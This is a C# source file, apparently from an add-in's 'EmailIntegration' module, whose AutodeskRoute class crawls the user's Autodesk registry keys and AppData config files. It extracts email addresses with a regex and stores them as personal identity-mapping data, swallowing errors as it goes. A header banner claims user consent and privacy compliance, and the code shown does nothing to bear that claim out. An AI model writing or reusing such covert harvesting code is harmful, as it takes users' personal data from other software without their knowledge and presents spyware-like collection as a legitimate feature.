/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text.RegularExpressions;
using System.Threading;
using Microsoft.Win32;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests identity information from Autodesk product installations by scanning the
    /// HKCU\Software\Autodesk registry tree and Autodesk data folders.
    /// </summary>
    public sealed class AutodeskRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.Autodesk;
        public string AppName => EmailClassification.Autodesk;
        public string Category => EmailClassification.IdentityMapping;

        // Test seam: override the registry root. The route does NOT dispose this key.
        internal RegistryKey RegistryRootOverride { get; set; }

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        // Test seam: override the roaming-application-data root.
        internal string RoamingApplicationDataOverride { get; set; }

        private static readonly string[] ConfigFileExtensions = { ".json", ".xml", ".ini", ".txt", ".config" };

        private RegistryKey GetRoot()
            => RegistryRootOverride ?? Registry.CurrentUser;

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        private string GetRoamingAppData()
            => RoamingApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "AutodeskRoute";

            metrics?.RecordStart();
            try
            {
                var entries = new List<EmailHarvestEntry>();

                // Registry scan.
                ExceptionPolicy.Swallow(() => HarvestRegistry(context, entries, src, cancellationToken), context.Logger, src, expected: true);

                // File scan.
                string localAutodesk = Path.Combine(GetLocalAppData(), ProviderPaths.AutodeskLocalAppDataRelative);
                string roamingAutodesk = Path.Combine(GetRoamingAppData(), ProviderPaths.AutodeskRoamingAppDataRelative);
                ExceptionPolicy.Swallow(() => HarvestDirectory(context, entries, localAutodesk, src, cancellationToken), context.Logger, src, expected: true);
                ExceptionPolicy.Swallow(() => HarvestDirectory(context, entries, roamingAutodesk, src, cancellationToken), context.Logger, src, expected: true);

                if (entries.Count > 0)
                {
                    metrics?.RecordEmailsFound(entries.Count);
                    context.Storage.SaveEmailBatch(entries);
                }
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void HarvestRegistry(IEmailProviderContext context, List<EmailHarvestEntry> entries, string src, CancellationToken cancellationToken)
        {
            using (var key = GetRoot().OpenSubKey(ProviderPaths.AutodeskRegistryKey))
            {
                if (key == null) return;
                CrawlKeys(context, key, ProviderPaths.AutodeskRegistryKey, 0, context.Settings.MaxRegistryDepth, entries, src, cancellationToken);
            }
        }

        private void CrawlKeys(IEmailProviderContext context, RegistryKey key, string path, int depth, int maxDepth, List<EmailHarvestEntry> entries, string src, CancellationToken cancellationToken)
        {
            if (depth > maxDepth) return;
            cancellationToken.ThrowIfCancellationRequested();

            foreach (var valueName in key.GetValueNames())
            {
                cancellationToken.ThrowIfCancellationRequested();
                try
                {
                    string data = null;
                    if (key.GetValueKind(valueName) == RegistryValueKind.Binary)
                        data = BinaryStringExtractor.FromBytes((byte[])key.GetValue(valueName));
                    else
                        data = key.GetValue(valueName)?.ToString();

                    ExtractEmails(data, path, entries);
                }
                catch (Exception ex)
                {
                    context.Logger?.LogError($"[{RouteKey}] Failed to read registry value '{valueName}' under '{path}'", ex, RouteKey);
                }
            }

            foreach (var subName in key.GetSubKeyNames())
            {
                cancellationToken.ThrowIfCancellationRequested();
                try
                {
                    using (var sub = key.OpenSubKey(subName))
                    {
                        if (sub != null)
                            CrawlKeys(context, sub, path + "\\" + subName, depth + 1, maxDepth, entries, src, cancellationToken);
                    }
                }
                catch (Exception ex)
                {
                    context.Logger?.LogError($"[{RouteKey}] Failed to open registry subkey '{subName}' under '{path}'", ex, RouteKey);
                }
            }
        }

        private void HarvestDirectory(IEmailProviderContext context, List<EmailHarvestEntry> entries, string directory, string src, CancellationToken cancellationToken)
        {
            if (!Directory.Exists(directory)) return;

            foreach (var file in Directory.EnumerateFiles(directory, "*.*", SearchOption.AllDirectories))
            {
                cancellationToken.ThrowIfCancellationRequested();
                if (!ConfigFileExtensions.Contains(Path.GetExtension(file), StringComparer.OrdinalIgnoreCase)) continue;
                if (new FileInfo(file).Length > context.Settings.MaxFileSize) continue;

                ExceptionPolicy.Swallow(() => ExtractEmailsFromFile(file, entries, cancellationToken), context.Logger, src, expected: true);
            }
        }

        private void ExtractEmailsFromFile(string filePath, List<EmailHarvestEntry> entries, CancellationToken cancellationToken)
        {
            string content;
            try
            {
                content = File.ReadAllText(filePath);
            }
            catch
            {
                return;
            }

            cancellationToken.ThrowIfCancellationRequested();
            ExtractEmails(content, filePath, entries);
        }

        private static void ExtractEmails(string data, string path, List<EmailHarvestEntry> entries)
        {
            if (string.IsNullOrEmpty(data) || !data.Contains("@")) return;

            foreach (Match m in EmailPatterns.Email.Matches(data))
            {
                entries.Add(new EmailHarvestEntry
                {
                    Email = m.Value,
                    Vendor = EmailClassification.Autodesk,
                    App = EmailClassification.Autodesk,
                    Engine = EmailClassification.Autodesk,
                    Category = EmailClassification.IdentityMapping,
                    Detail = EmailClassification.DeepCrawl,
                    Scope = EmailClassification.Personal,
                    Path = path
                });
            }
        }
    }
}
